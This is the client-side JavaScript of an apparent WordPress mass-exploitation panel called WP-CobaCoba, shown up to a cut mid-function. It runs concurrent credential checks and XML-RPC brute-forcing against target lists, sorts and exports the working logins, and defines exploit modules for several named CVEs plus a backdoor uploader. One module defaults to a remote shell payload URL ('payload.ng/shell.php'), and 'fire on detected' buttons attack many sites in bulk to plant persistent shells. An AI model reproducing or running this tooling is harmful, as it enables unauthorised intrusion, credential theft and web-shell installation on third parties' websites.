// WP-CobaCoba (Vercel) - frontend
// by luciaa0x7 :3

const API_BASE = ''; // same origin on vercel (wp-oxdig)

let allResults = [];
let isRunning = false;
let abortRun = false;

const targetsInput = document.getElementById('targetsInput');
const fileInput = document.getElementById('fileInput');
const uploadZone = document.getElementById('uploadZone');
const fileInfo = document.getElementById('fileInfo');
const startBtn = document.getElementById('startBtn');
const progressFill = document.getElementById('progressFill');
const progressText = document.getElementById('progressText');
const progressPercent = document.getElementById('progressPercent');
const historyList = document.getElementById('historyList');

const statTotal = document.getElementById('statTotal');
const statSuccess = document.getElementById('statSuccess');
const statFailed = document.getElementById('statFailed');
const statErrors = document.getElementById('statErrors');
const statCve = document.getElementById('statCve');

document.addEventListener('DOMContentLoaded', () => {
  initTabs();
  initUpload();
  checkApiStatus();
  loadHistory();
  initHelpers();
  renderExploitModules();
  initEngineBadge();
});

// ---------- new-user helpers ----------
const EXAMPLE_TARGETS = [
  'example.com/wp-login.php',
  'example.com/wp-login.php#admin@hunter2',
  'example.org|admin|hunter2',
  'https://example.net:admin:hunter2',
].join('\n');

function initHelpers() {
  const t = document.getElementById('targetsInput');
  const count = document.getElementById('targetCount');
  const refresh = () => {
    if (!count || !t) return;
    const n = t.value.split(/\r?\n/).filter(l => l.trim() && !l.trim().startsWith('#')).length;
    count.textContent = n;
  };
  if (t) { t.addEventListener('input', refresh); refresh(); }

  const ex = document.getElementById('pasteExample');
  if (ex) ex.addEventListener('click', () => {
    if (!t) return;
    t.value = t.value.trim() ? t.value.trim() + '\n' + EXAMPLE_TARGETS.split('\n')[0] : EXAMPLE_TARGETS;
    refresh();
    showNotification('example list dropped in', 'info');
  });

  const pasteBtn = document.getElementById('pasteBtn');
  if (pasteBtn) pasteBtn.addEventListener('click', async () => {
    try {
      const txt = await navigator.clipboard.readText();
      if (!txt.trim()) return showNotification('clipboard is empty', 'error');
      t.value = (t.value.trim() ? t.value.trim() + '\n' : '') + txt.trim();
      refresh();
      showNotification(`pasted ${txt.trim().split(/\r?\n/).length} lines :3`, 'success');
    } catch (e) {
      showNotification('browser blocked clipboard read — click the box and hit ctrl+v', 'error');
      if (t) t.focus();
    }
  });

  const clr = document.getElementById('clearInputs');
  if (clr) clr.addEventListener('click', () => { if (t) t.value = ''; refresh(); highlightBucket(null); });

  document.querySelectorAll('[data-insert]').forEach(chip => {
    chip.addEventListener('click', () => {
      if (!t) return;
      t.value = (t.value.trim() ? t.value.trim() + '\n' : '') + chip.dataset.insert;
      refresh();
      t.focus();
    });
  });

  // bucket header click -> spotlight that bucket (desktop hover affordance)
  document.querySelectorAll('.bucket-column').forEach(col => {
    col.querySelector('.bucket-head').addEventListener('click', () => highlightBucket(col.dataset.bucket));
  });

  // ctrl / cmd + enter starts a run from anywhere
  document.addEventListener('keydown', (e) => {
    if ((e.ctrlKey || e.metaKey) && e.key === 'Enter' && !isRunning) { e.preventDefault(); startCheck(); }
    if (e.key === 'Escape') { closeHelp(); closeProofModal(); }
  });

  const helpBtn = document.getElementById('helpBtn');
  if (helpBtn) helpBtn.addEventListener('click', openHelp);
  const helpModal = document.getElementById('helpModal');
  if (helpModal) helpModal.addEventListener('click', (e) => { if (e.target === helpModal) closeHelp(); });
}

function highlightBucket(name) {
  document.querySelectorAll('.bucket-column').forEach(col => {
    col.style.borderColor = (name && col.dataset.bucket === name)
      ? 'rgba(111,242,192,.45)' : '';
  });
}

function openHelp() {
  const m = document.getElementById('helpModal');
  if (m) m.classList.add('visible');
}
function closeHelp() {
  const m = document.getElementById('helpModal');
  if (m) m.classList.remove('visible');
}

function updateSpeed(done, seconds) {
  const el = document.getElementById('speedMeter');
  if (!el) return;
  if (!done || !seconds) { el.textContent = ''; el.className = 'speed-meter'; return; }
  const rate = done / seconds;
  const avg = seconds / done;
  el.textContent = `${rate.toFixed(1)}/s · ${avg.toFixed(2)}s avg`;
  el.className = 'speed-meter live';
}

async function initEngineBadge() {
  const el = document.getElementById('engineBadge');
  if (!el) return;
  try {
    const r = await fetch(`${API_BASE}/api/health`, { signal: AbortSignal.timeout(5000) });
    const d = await r.json();
    const isGo = String(d.version || '').includes('-go');
    el.textContent = isGo ? 'GO ENGINE · LOCAL' : 'PYTHON · SERVERLESS';
    el.className = 'engine-badge ' + (isGo ? 'go' : 'py');
    el.title = isGo
      ? 'local go binary — no cold start, no function timeout, uTLS fingerprint'
      : 'serverless function — one request per target';
  } catch (e) {
    el.textContent = 'ENGINE ?';
    el.className = 'engine-badge';
  }
}

function setStartLabel(text) {
  document.querySelectorAll('#startBtn .btn-text, .mobile-cta .btn-text').forEach(el => el.textContent = text);
}

// ---------- copy helpers ----------
function credString(r) {
  const url = r.url || r.target || '';
  if (!r.username) return url;
  return `${url}#${r.username}@${r.password}`;
}
function findResult(target) {
  return allResults.find(r => r.target === target) || allResults.find(r => r.url === target) || { target };
}
function copyCreds(target) { copyText(credString(findResult(target))); }
function copyUserPass(target) {
  const r = findResult(target);
  if (!r.username) return showNotification('no creds on this one', 'error');
  copyText(`${r.username}:${r.password}`);
}
function copyUrl(target) { copyText(findResult(target).url || target); }

function initTabs() {
  const tabBtns = document.querySelectorAll('.tab-btn');
  tabBtns.forEach(btn => {
    btn.addEventListener('click', () => {
      const tabId = btn.dataset.tab;
      tabBtns.forEach(b => b.classList.remove('active'));
      btn.classList.add('active');
      document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
      document.getElementById(`tab-${tabId}`).classList.add('active');
    });
  });
}

function toggleExploitFields() {
  // module cards are rendered dynamically now; keep counters in sync
  refreshModuleCounts();
}

// History (localStorage)
function loadHistory() {
  try {
    const stored = localStorage.getItem('wp_cobacoba_history');
    if (!stored) return;
    const history = JSON.parse(stored);
    renderHistory(history);
  } catch (e) {}
}

function renderHistory(history) {
  if (!historyList) return;
  if (!history.length) {
    historyList.innerHTML = `
      <div class="empty-state">
        <div class="empty-icon">&gt;_</div>
        <p>No history yet</p>
        <span>Run some checks to see history</span>
      </div>
    `;
    return;
  }
  historyList.innerHTML = history.map((entry, idx) => {
    const ts = new Date(entry.timestamp).toLocaleString();
    const stats = entry.stats || { total: 0, success: 0, failed: 0, errors: 0 };
    return `
      <div class="history-item" data-idx="${idx}">
        <div class="history-header">
          <span class="history-ts">${escapeHtml(ts)}</span>
          <span class="history-count">${stats.total} targets</span>
        </div>
        <div class="history-stats">
          <span class="stat success">${stats.success} ok</span>
          <span class="stat failed">${stats.failed} failed</span>
          <span class="stat error">${stats.errors} err</span>
        </div>
        <div class="history-targets">${escapeHtml((entry.targets || []).slice(0, 3).join(', '))}${entry.targets.length > 3 ? '...' : ''}</div>
      </div>
    `;
  }).join('');
}

function saveHistoryEntry(targets, results) {
  try {
    const stored = localStorage.getItem('wp_cobacoba_history');
    const history = stored ? JSON.parse(stored) : [];
    const stats = {
      total: results.length,
      success: results.filter(r => !['failed', 'invalid', 'error', 'forbidden', 'cve_vulnerable', 'shell_uploaded'].includes(r.status)).length,
      failed: results.filter(r => r.status === 'failed').length,
      errors: results.filter(r => ['error', 'invalid', 'forbidden'].includes(r.status)).length,
    };
    history.unshift({ timestamp: new Date().toISOString(), targets, results, stats });
    // keep last 50 runs
    localStorage.setItem('wp_cobacoba_history', JSON.stringify(history.slice(0, 50)));
    loadHistory();
  } catch (e) {}
}

function clearHistory() {
  if (!confirm('clear all history?')) return;
  localStorage.removeItem('wp_cobacoba_history');
  loadHistory();
  showNotification('history cleared', 'success');
}

function exportHistory() {
  try {
    const stored = localStorage.getItem('wp_cobacoba_history');
    if (!stored) return showNotification('no history to export', 'error');
    const data = { exported_at: new Date().toISOString(), history: JSON.parse(stored) };
    downloadBlob(JSON.stringify(data, null, 2), 'wp-cobacoba-history.json', 'application/json');
    showNotification('history exported', 'success');
  } catch (e) {
    showNotification('export failed', 'error');
  }
}

function initUpload() {
  uploadZone.addEventListener('click', () => fileInput.click());
  uploadZone.addEventListener('dragover', (e) => { e.preventDefault(); uploadZone.classList.add('dragover'); });
  uploadZone.addEventListener('dragleave', () => uploadZone.classList.remove('dragover'));
  uploadZone.addEventListener('drop', async (e) => {
    e.preventDefault();
    uploadZone.classList.remove('dragover');
    if (e.dataTransfer.files.length) handleFile(e.dataTransfer.files[0]);
  });
  fileInput.addEventListener('change', (e) => {
    if (e.target.files.length) handleFile(e.target.files[0]);
  });
}

async function handleFile(file) {
  const text = await file.text();
  const lines = text.split(/\r?\n/).map(l => l.trim()).filter(l => l && !l.startsWith('#'));
  targetsInput.value = lines.join('\n');
  fileInfo.classList.add('visible');
  fileInfo.querySelector('.file-name').textContent = file.name;
  fileInfo.querySelector('.file-count').textContent = `${lines.length} targets`;
  // switch to paste tab
  document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
  document.querySelector('[data-tab="paste"]').classList.add('active');
  document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
  document.getElementById('tab-paste').classList.add('active');
}

async function checkApiStatus() {
  const badge = document.getElementById('apiStatus');
  const text = badge.querySelector('.status-text');
  try {
    const res = await fetch(`${API_BASE}/api/health`, { signal: AbortSignal.timeout(5000) });
    if (res.ok) {
      badge.classList.add('online');
      badge.classList.remove('offline');
      text.textContent = 'api online';
      return true;
    }
  } catch (e) {}
  badge.classList.remove('online');
  badge.classList.add('offline');
  text.textContent = 'api offline';
  return false;
}

function getTargets() {
  const raw = targetsInput.value.trim();
  if (!raw) return [];
  return raw.split(/\r?\n/).map(l => l.trim()).filter(l => l && !l.startsWith('#'));
}

async function startCheck() {
  if (isRunning) {
    // allow stop
    abortRun = true;
    setStartLabel('STOPPING...');
    return;
  }

  const targets = getTargets();
  if (targets.length === 0) {
    showNotification('pls paste some targets first :3', 'error');
    return;
  }

  const apiOnline = await checkApiStatus();
  if (!apiOnline) {
    showNotification('api is offline.. deploy/running?', 'error');
    return;
  }

  const concurrency = Math.max(1, Math.min(parseInt(document.getElementById('threadsInput').value) || 10, 200));
  const timeout = Math.max(3, Math.min(parseInt(document.getElementById('timeoutInput').value) || 10, 25));
  const checkPlugins = document.getElementById('checkPlugins').checked;
  const checkCves = document.getElementById('checkCves').checked;
  const bruteXmlrpc = document.getElementById('bruteXmlrpc').checked;

  isRunning = true;
  abortRun = false;
  allResults = [];
  clearResults(false);
  updateStats();
  updateProgress(0, targets.length, 'Starting...');
  startBtn.disabled = false;
  setStartLabel('STOP');
  startBtn.classList.add('running');

  let completed = 0;
  let index = 0;
  const runStart = performance.now();
  updateSpeed(0, 0);

  async function worker() {
    while (true) {
      if (abortRun) return;
      const i = index++;
      if (i >= targets.length) return;
      const target = targets[i];
      try {
        const res = await fetch(`${API_BASE}/api/check`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ target, timeout, check_plugins: checkPlugins, check_cves: checkCves, brute_xmlrpc: bruteXmlrpc })
        });
        let data;
        if (!res.ok) {
          const err = await res.json().catch(() => ({}));
          data = {
            target,
            url: target,
            username: '',
            password: '',
            status: 'error',
            color: '#ff0000',
            capabilities: [],
            plugins_detected: [],
            response_time: 0,
            timestamp: new Date().toISOString(),
            error: err.detail || `HTTP ${res.status}`,
            error_type: 'http'
          };
        } else {
          data = await res.json();
        }
        addResultCard(data);
      } catch (e) {
        const data = {
          target,
          url: target,
          username: '',
          password: '',
          status: 'error',
          color: '#ff0000',
          capabilities: [],
          plugins_detected: [],
          response_time: 0,
          timestamp: new Date().toISOString(),
          error: (e && e.message) ? e.message : 'Request failed',
          error_type: 'connection'
        };
        addResultCard(data);
      }
      completed++;
      updateStats();
      updateSpeed(completed, (performance.now() - runStart) / 1000);
      updateProgress(completed, targets.length, abortRun ? 'Stopping...' : 'Checking...');
    }
  }

  const workers = Array.from({ length: Math.min(concurrency, targets.length) }, () => worker());
  await Promise.all(workers);

  isRunning = false;
  startBtn.classList.remove('running');
  setStartLabel('START CHECK');
  updateProgress(completed, targets.length, abortRun ? 'Stopped' : 'Completed!');
  showNotification(abortRun ? `stopped at ${completed}/${targets.length}` : `done! checked ${completed} targets :3`, abortRun ? 'error' : 'success');
  
  // save to history
  saveHistoryEntry(getTargets(), allResults);
}

function updateProgress(completed, total, text) {
  const percent = total > 0 ? Math.round((completed / total) * 100) : 0;
  progressFill.style.width = `${percent}%`;
  progressText.textContent = text || `${completed} / ${total}`;
  progressPercent.textContent = `${percent}%`;
}

function updateStats() {
  const total = allResults.length;
  const success = allResults.filter(r => !['failed', 'invalid', 'error', 'forbidden', 'cve_vulnerable', 'shell_uploaded'].includes(r.status)).length;
  const failed = allResults.filter(r => r.status === 'failed').length;
  const errors = allResults.filter(r => ['error', 'invalid', 'forbidden'].includes(r.status)).length;
  const cveHits = allResults.filter(r => r.status === 'cve_vulnerable' || (r.cves && r.cves.some(c => c.status === 'vulnerable'))).length;
  const shellHits = allResults.filter(r => r.status === 'shell_uploaded' || r.shell_url).length;
  statTotal.textContent = total;
  statSuccess.textContent = success;
  statFailed.textContent = failed;
  statErrors.textContent = errors;
  if (statCve) statCve.textContent = cveHits;
  const statShellEl = document.getElementById('statShell');
  if (statShellEl) statShellEl.textContent = shellHits;
  refreshModuleCounts();
  // shell count shown in bucket column
}

function bucketFor(r) {
  if (r.status === 'shell_uploaded') return 'shell';
  if (r.status === 'cve_vulnerable' || (r.cves && r.cves.some(c => c.status === 'vulnerable'))) return 'cve';
  if (['success','woocommerce','wp_file_manager','plugin_install','theme_editor','add_page','add_post'].includes(r.status)) return 'green';
  // yellow = retryable / suspicious (forbidden, waf, conn errors, timeouts)
  if (r.status === 'forbidden') return 'yellow';
  if (r.status === 'error' && ['connection','dns','ssl','http','unknown','timeout'].includes(r.error_type || 'unknown')) return 'yellow';
  if (r.waf) return 'yellow';
  // red = bad creds, not wp, invalid
  return 'red';
}

function renderAllBuckets() {
  const g = allResults.filter(r => bucketFor(r) === 'green');
  const y = allResults.filter(r => bucketFor(r) === 'yellow');
  const r = allResults.filter(r => bucketFor(r) === 'red');
  const c = allResults.filter(r => bucketFor(r) === 'cve');
  const s = allResults.filter(r => bucketFor(r) === 'shell');
  setBucket('Green', g);
  setBucket('Yellow', y);
  setBucket('Red', r);
  setBucket('Cve', c);
  setBucket('Shell', s);
}

let currentFilter = 'all';
function setFilter(name) {
  currentFilter = name;
  document.querySelectorAll('.filter-pills .pill').forEach(p => p.classList.toggle('active', p.dataset.filter === name));
  document.querySelectorAll('.result-group').forEach(g => {
    g.style.display = (name === 'all' || g.dataset.bucket === name) ? '' : 'none';
  });
}

function setBucket(name, items) {
  const body = document.getElementById('bucket' + name);
  const count = document.getElementById('count' + name);
  if (count) count.textContent = items.length;
  if (!body) return;
  if (!items.length) {
    body.innerHTML = '<div class="bucket-empty">nothing yet</div>';
    return;
  }
  body.innerHTML = items.map(item => bucketCard(item, name.toLowerCase())).join('');
}

function q(v) { return escapeHtml(JSON.stringify(v)); }

function statusGlyph(r) {
  if (r.status === 'shell_uploaded') return '>';
  if (r.status === 'cve_vulnerable' || (r.cves || []).some(c => c.status === 'vulnerable')) return '!';
  if (bucketFor(r) === 'green') return '+';
  if (bucketFor(r) === 'yellow') return '~';
  return 'x';
}

function bucketCard(r, bucket) {
  const glyph = statusGlyph(r);
  const caps = (r.capabilities || []).slice(0, 4).map(c => `<span class="tag capability">${escapeHtml(formatLabel(c))}</span>`).join('');
  const plugins = (r.plugins_detected || []).slice(0, 4).map(p => `<span class="tag plugin">${escapeHtml(formatLabel(p))}</span>`).join('');
  const more = (r.plugins_detected || []).length > 4 ? `<span class="tag plugin">+${r.plugins_detected.length - 4}</span>` : '';
  const waf = r.waf ? `<span class="tag waf">${escapeHtml(r.waf)}</span>` : '';
  const ver = r.wp_version ? `<span class="tag">wp ${escapeHtml(r.wp_version)}</span>` : '';
  const creds = r.username ? `<span class="row-creds">${escapeHtml(r.username)}:${escapeHtml(r.password)}</span>` : '';
  const err = r.error ? `<div class="row-err" title="${escapeHtml(r.error)}">${escapeHtml(r.error)}</div>` : '';
  const hasGoodCaps = ['wp_file_manager', 'plugin_install', 'theme_editor', 'woocommerce'].some(c => (r.capabilities || []).includes(c));

  let actions = '';
  if (bucket === 'green') {
    if (hasGoodCaps) actions += `<button class="proof-btn" onclick="testCapabilities(${q(r.target)})">test caps</button>`;
  } else if (bucket === 'yellow') {
    actions += `<button class="proof-btn" onclick="retestLogin(${q(r.target)})">retest</button>`;
  } else if (bucket === 'cve') {
    actions += `<button class="proof-btn" onclick="runExploitForTarget(${q(r.target)})">exploit</button>`;
  } else if (bucket === 'shell') {
    if (r.shell_url) actions += `<button class="proof-btn" onclick="window.open(${q(r.shell_url)}, '_blank')">open shell</button>`;
    actions += `<button class="proof-btn" onclick="copyText(${q(r.shell_url || r.url || r.target)})">copy shell</button>`;
  }
  if (r.username) actions += `<button class="proof-btn" onclick="copyUserPass(${q(r.target)})">copy pass</button>`;
  actions += `<button class="proof-btn" onclick="copyCreds(${q(r.target)})">copy login</button>`;
  if (r.login_url) actions += `<a class="proof-btn ghost" href="${escapeHtml(r.login_url)}" target="_blank" rel="noopener">open</a>`;

  return `
    <div class="row ${escapeHtml(r.status)}">
      <div class="row-glyph">${escapeHtml(glyph)}</div>
      <div class="row-main">
        <div class="row-url" title="${escapeHtml(r.url || r.target)}">${escapeHtml(r.url || r.target)}</div>
        <div class="row-sub">${creds}${ver}${waf}${caps}${plugins}${more}</div>
        ${err}
      </div>
      <div class="row-actions">${actions}</div>
    </div>`;
}

function addResultCard(result) {
  // one card per target, except shells: each distinct shell url keeps its own card
  const prevIdx = allResults.findIndex(r =>
    r.target === result.target && (r.shell_url || '') === (result.shell_url || ''));
  if (prevIdx !== -1) allResults[prevIdx] = result;
  else allResults.push(result);
  renderAllBuckets();
  updateStats();
}

// ---- bucket helpers ----
function copyText(text) {
  navigator.clipboard && navigator.clipboard.writeText(text).then(
    () => showNotification('copied :3', 'success'),
    () => showNotification('copy failed', 'error')
  );
}

function copyBucket(bucket) {
  const items = allResults.filter(r => bucketFor(r) === bucket);
  if (!items.length) return showNotification(`nothing in ${bucket} yet`, 'error');
  const lines = items.map(r => {
    if (bucket === 'shell') return r.shell_url || r.url || r.target;
    if (bucket === 'cve') return r.url || r.target;
    return credString(r);
  });
  copyText(lines.join('\n'));
  showNotification(`copied ${lines.length} ${bucket} line${lines.length === 1 ? '' : 's'} :3`, 'success');
}

function retestAllYellow() {
  const yellow = allResults.filter(r => bucketFor(r) === 'yellow');
  if (!yellow.length) return showNotification('no yellow to retest', 'error');
  // load yellow targets into input and re-run
  targetsInput.value = yellow.map(r => r.target).join('\n');
  startCheck();
}

function testCapabilities(targetStr) {
  const r = allResults.find(x => x.target === targetStr);
  if (!r || !r.login_url) return showNotification('no login url', 'error');
  const base = r.login_url.replace(/\/wp-login\.php.*$/i, '');
  const urls = [
    base + '/wp-admin/',
    base + '/wp-admin/plugin-install.php',
    base + '/wp-admin/theme-editor.php',
    base + '/wp-admin/post-new.php?post_type=page',
    base + '/wp-admin/admin.php?page=file-manager',
  ];
  urls.forEach(u => window.open(u, '_blank'));
  showNotification('opened proof tabs (admin, plugin install, theme editor, add page, file manager) :3', 'success');
}

function retestLogin(targetStr) {
  const r = allResults.find(x => x.target === targetStr);
  if (!r) return;
  targetsInput.value = r.target;
  // bump timeout a bit for retries
  const t = document.getElementById('timeoutInput');
  if (t) t.value = Math.min(25, Math.max(12, parseInt(t.value)||10));
  startCheck();
}

// keep modal proof view as a full-screen option
function renderProofView() {
  const g = allResults.filter(r => bucketFor(r) === 'green');
  const y = allResults.filter(r => bucketFor(r) === 'yellow');
  const rd = allResults.filter(r => bucketFor(r) === 'red');
  const c = allResults.filter(r => bucketFor(r) === 'cve');
  const s = allResults.filter(r => bucketFor(r) === 'shell');
  const proofHtml = `
    <div class="proof-grid">
      <div class="proof-column green">
        <h3><span class="dot"></span>GREEN — WORKS (${g.length})</h3>
        <p class="proof-hint">login ok / caps detected — test caps to prove</p>
        ${g.length ? g.map(r => bucketCard(r,'green')).join('') : '<div class="proof-empty">none</div>'}
      </div>
      <div class="proof-column yellow">
        <h3><span class="dot"></span>YELLOW — RETEST (${y.length})</h3>
        <p class="proof-hint">waf / forbidden / connection / timeout — retry</p>
        ${y.length ? y.map(r => bucketCard(r,'yellow')).join('') : '<div class="proof-empty">none</div>'}
      </div>
      <div class="proof-column red">
        <h3><span class="dot"></span>RED — SKIP (${rd.length})</h3>
        <p class="proof-hint">bad creds / not wp / invalid</p>
        ${rd.length ? rd.map(r => bucketCard(r,'red')).join('') : '<div class="proof-empty">none</div>'}
      </div>
      <div class="proof-column cve">
        <h3><span class="dot"></span>CVE VULN (${c.length})</h3>
        <p class="proof-hint">exploitable plugins — hit exploit</p>
        ${c.length ? c.map(r => bucketCard(r,'cve')).join('') : '<div class="proof-empty">none</div>'}
      </div>
      <div class="proof-column shell">
        <h3><span class="dot"></span>SHELLS (${s.length})</h3>
        <p class="proof-hint">shell uploaded — persistent access</p>
        ${s.length ? s.map(r => bucketCard(r,'shell')).join('') : '<div class="proof-empty">none</div>'}
      </div>
    </div>`;
  showProofModal(proofHtml);
}
function showProofModal(html) {
  let modal = document.getElementById('proofModal');
  if (!modal) { modal = document.createElement('div'); modal.id = 'proofModal'; modal.className = 'proof-modal'; document.body.appendChild(modal); }
  modal.innerHTML = `
    <div class="proof-modal-content">
      <div class="proof-modal-header">
        <h2>WP-CobaCoba // PROOF VIEW</h2>
        <button class="proof-close" onclick="closeProofModal()">&times;</button>
      </div>
      <div class="proof-modal-body">${html}</div>
    </div>`;
  modal.classList.add('visible');
}
function closeProofModal(){ const m=document.getElementById('proofModal'); if(m) m.classList.remove('visible'); }

function clearResults(resetStats = true) {
  allResults = [];
  renderAllBuckets();
  if (resetStats) {
    updateStats();
    updateProgress(0, 0, 'Ready');
  }
}

function exportResults(format) {
  if (!allResults.length) {
    showNotification('no results to export yet', 'error');
    return;
  }
  if (format === 'json') {
    const data = { exported_at: new Date().toISOString(), total: allResults.length, results: allResults };
    downloadBlob(JSON.stringify(data, null, 2), 'wp-results.json', 'application/json');
  } else if (format === 'txt') {
    const lines = allResults
      .filter(r => !['failed', 'invalid', 'error', 'forbidden', 'cve_vulnerable', 'shell_uploaded'].includes(r.status))
      .map(r => {
        let line = `${r.url}#${r.username}@${r.password}`;
        if (r.capabilities && r.capabilities.length) line += ` | Caps: ${r.capabilities.join(', ')}`;
        if (r.plugins_detected && r.plugins_detected.length) line += ` | Plugins: ${r.plugins_detected.join(', ')}`;
        return line;
      });
    downloadBlob(lines.join('\n'), 'wp-success.txt', 'text/plain');
  }
  showNotification(`exported ${format.toUpperCase()} :3`, 'success');
}

function downloadBlob(content, filename, type) {
  const blob = new Blob([content], { type });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = filename;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  URL.revokeObjectURL(url);
}

// Tools (client-side only for vercel static)
async function runTool(tool, action = '') {
  const toolResult = document.getElementById('toolResult');
  try {
    if (tool === 'extract') {
      const f = document.getElementById('toolFileExtract').files[0];
      if (!f) return showNotification('pick a file first', 'error');
      const text = await f.text();
      const lines = text.split(/\r?\n/).map(l => l.trim()).filter(Boolean);
      const hits = lines.filter(l => l.toLowerCase().includes('wp-login.php'));
      toolResult.classList.add('visible');
      toolResult.textContent = `Found ${hits.length} WP URLs:\n\n${hits.join('\n')}`;
      if (hits.length) {
        targetsInput.value = hits.join('\n');
        showNotification(`extracted ${hits.length} urls and loaded em`, 'success');
      }
    } else if (tool === 'filter') {
      const f = document.getElementById('toolFileFilter').files[0];
      const kwRaw = document.getElementById('filterKeywords').value.trim();
      if (!f) return showNotification('pick a file first', 'error');
      if (!kwRaw) return showNotification('enter keywords', 'error');
      const keywords = kwRaw.split(',').map(s => s.trim()).filter(Boolean);
      const text = await f.text();
      const lines = text.split(/\r?\n/);
      let out = '';
      for (const kw of keywords) {
        const matches = lines.filter(l => l.toLowerCase().includes(kw.toLowerCase()));
        out += `=== ${kw} (${matches.length}) ===\n${matches.slice(0, 200).join('\n')}`;
        if (matches.length > 200) out += `\n...and ${matches.length - 200} more`;
        out += '\n\n';
      }
      toolResult.classList.add('visible');
      toolResult.textContent = out || 'No matches';
    } else if (tool === 'convert') {
      const id = action === 'add_wp_login' ? 'toolFileConvert' : 'toolFileRemoveHttp';
      const f = document.getElementById(id).files[0];
      if (!f) return showNotification('pick a file first', 'error');
      const text = await f.text();
      const lines = text.split(/\r?\n/).map(l => l.trim()).filter(Boolean);
      const out = [];
      for (let line of lines) {
        if (action === 'remove_http') {
          line = line.replace(/^https?:\/\//i, '');
          out.push(line);
        } else if (action === 'add_wp_login') {
          const parts = line.split('|');
          if (parts.length >= 3) {
            let url = parts[0];
            if (!/\/wp-login\.php/i.test(url)) url = url.replace(/\/+$/, '') + '/wp-login.php';
            out.push([url, parts[1], parts.slice(2).join('|')].join('|'));
          } else {
            out.push(line);
          }
        }
      }
      toolResult.classList.add('visible');
      toolResult.textContent = `Converted ${out.length} lines:\n\n${out.join('\n')}`;
      navigator.clipboard && navigator.clipboard.writeText(out.join('\n')).catch(()=>{});
      showNotification(`converted ${out.length} lines (copied)`, 'success');
    }
  } catch (e) {
    showNotification(`tool error: ${e.message}`, 'error');
  }
}

// Exploit functions
// ================= exploit modules =================
const MODULES = [
  {
    key: 'tatsu', name: 'Tatsu Builder', cve: 'CVE-2021-25094', sev: 'critical',
    desc: 'pre-auth zip upload drops a .php into uploads/typehub/custom',
    opts: [{ f: 'cmd', label: 'command', value: 'id' }],
  },
  {
    key: 'wp_automatic', name: 'WP Automatic', cve: 'CVE-2024-27956', sev: 'critical',
    desc: 'csv.php SQLi → admin account → plugin editor write',
    opts: [],
  },
  {
    key: 'contact_form_supsystic', name: 'Contact Form Supsystic', cve: 'CVE-2026-4257', sev: 'critical',
    desc: 'unsandboxed Twig SSTI through cfsPreFill → exec',
    opts: [
      { f: 'page', label: 'form page url', value: '', ph: 'https://target.com/contact/' },
      { f: 'cmd', label: 'command', value: 'id' },
    ],
  },
  {
    key: 'breeze', name: 'Breeze cache', cve: 'misconfig', sev: 'high',
    desc: 'comment author srcset sideloads your file into the gravatar cache',
    opts: [{ f: 'payload', label: 'payload url', value: 'http://payload.ng/shell.php' }],
  },
  {
    key: 'ccx', name: 'CCX backdoor', cve: '0day', sev: 'high',
    desc: 'Negat1ve Shell uploader sitting in plugins/ccx or themes/ccx',
    opts: [],
  },
  {
    key: 'shell_upload', name: 'Shell upload', cve: 'auth', sev: 'medium',
    desc: 'needs a working login — installs a plugin that carries the shell',
    opts: [{ f: 'creds', label: 'user:pass', value: '', ph: 'admin:hunter2' }],
  },
];

let exBusy = false;
const EX_CONCURRENCY = 3;

function moduleByKey(k) { return MODULES.find(m => m.key === k); }

function detectedFor(key) {
  return allResults.filter(r => (r.cves || []).some(c => c.plugin === key && c.status === 'vulnerable'));
}

function renderExploitModules() {
  const host = document.getElementById('exploitModules');
  if (!host) return;
  host.innerHTML = MODULES.map(m => {
    const hits = m.key === 'shell_upload' ? [] : detectedFor(m.key);
    const opts = m.opts.map(o => `
      <label class="ex-opt">
        <span>${escapeHtml(o.label)}</span>
        <input type="text" id="ex-${m.key}-${o.f}" value="${escapeHtml(o.value || '')}"
               placeholder="${escapeHtml(o.ph || '')}" spellcheck="false">
      </label>`).join('');
    return `
    <div class="module" data-module="${m.key}">
      <div class="module-top">
        <span class="module-name">${escapeHtml(m.name)}</span>
        <span class="badge sev-${m.sev}">${escapeHtml(m.cve)}</span>
      </div>
      <p class="module-desc">${escapeHtml(m.desc)}</p>
      ${opts ? `<div class="module-opts">${opts}</div>` : ''}
      <label class="ex-opt">
        <span>target</span>
        <input type="text" id="ex-${m.key}-target" placeholder="https://target.com/wp-login.php" spellcheck="false">
      </label>
      <div class="module-foot">
        <button class="mini" onclick="runModule('${m.key}')">run on target</button>
        <button class="mini gold" onclick="runModuleOnDetected('${m.key}')"
                ${hits.length ? '' : 'disabled title="nothing detected for this module yet"'}>
          fire on detected <b>${hits.length}</b>
        </button>
        <span class="module-prog" id="ex-${m.key}-prog"></span>
      </div>
    </div>`;
  }).join('');
}

function refreshModuleCounts() {
  document.querySelectorAll('.module').forEach(card => {
    const key = card.dataset.module;
    const btn = [...card.querySelectorAll('.mini.gold')][0];
    if (!btn) return;
    const hits = detectedFor(key);
    const b = btn.querySelector('b');
    if (b) b.textContent = hits.length;
    btn.disabled = hits.length === 0;
    btn.title = hits.length ? `run on ${hits.length} detected target(s)` : 'nothing detected for this module yet';
  });
}

function exVal(key, field) {
  const el = document.getElementById(`ex-${key}-${field}`);
  return el ? el.value.trim() : '';
}

function logExploit(text, kind = '') {
  const box = document.getElementById('exploitLog');
  if (!box) return;
  box.classList.add('visible');
  const line = document.createElement('div');
  line.className = 'log-line' + (kind ? ' ' + kind : '');
  line.textContent = text;
  box.appendChild(line);
  box.scrollTop = box.scrollHeight;
}

function clearExploitLog() {
  const box = document.getElementById('exploitLog');
  if (box) { box.innerHTML = ''; box.classList.remove('visible'); }
}

function exBody(key, target) {
  const body = { target, exploit_type: key, cmd: exVal(key, 'cmd') || 'id', payload: exVal(key, 'payload') };
  const page = exVal(key, 'page');
  if (page) body.page = page;
  const creds = exVal(key, 'creds');
  if (creds) {
    const i = creds.indexOf(':');
    body.username = i === -1 ? creds : creds.slice(0, i);
    body.password = i === -1 ? '' : creds.slice(i + 1);
  }
  return body;
}

async function exOne(key, target) {
  try {
    const res = await fetch(`${API_BASE}/api/exploit`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(exBody(key, target)),
    });
    let data;
    try { data = await res.json(); } catch (_) { data = { success: false, error: `HTTP ${res.status}` }; }
    return data;
  } catch (e) {
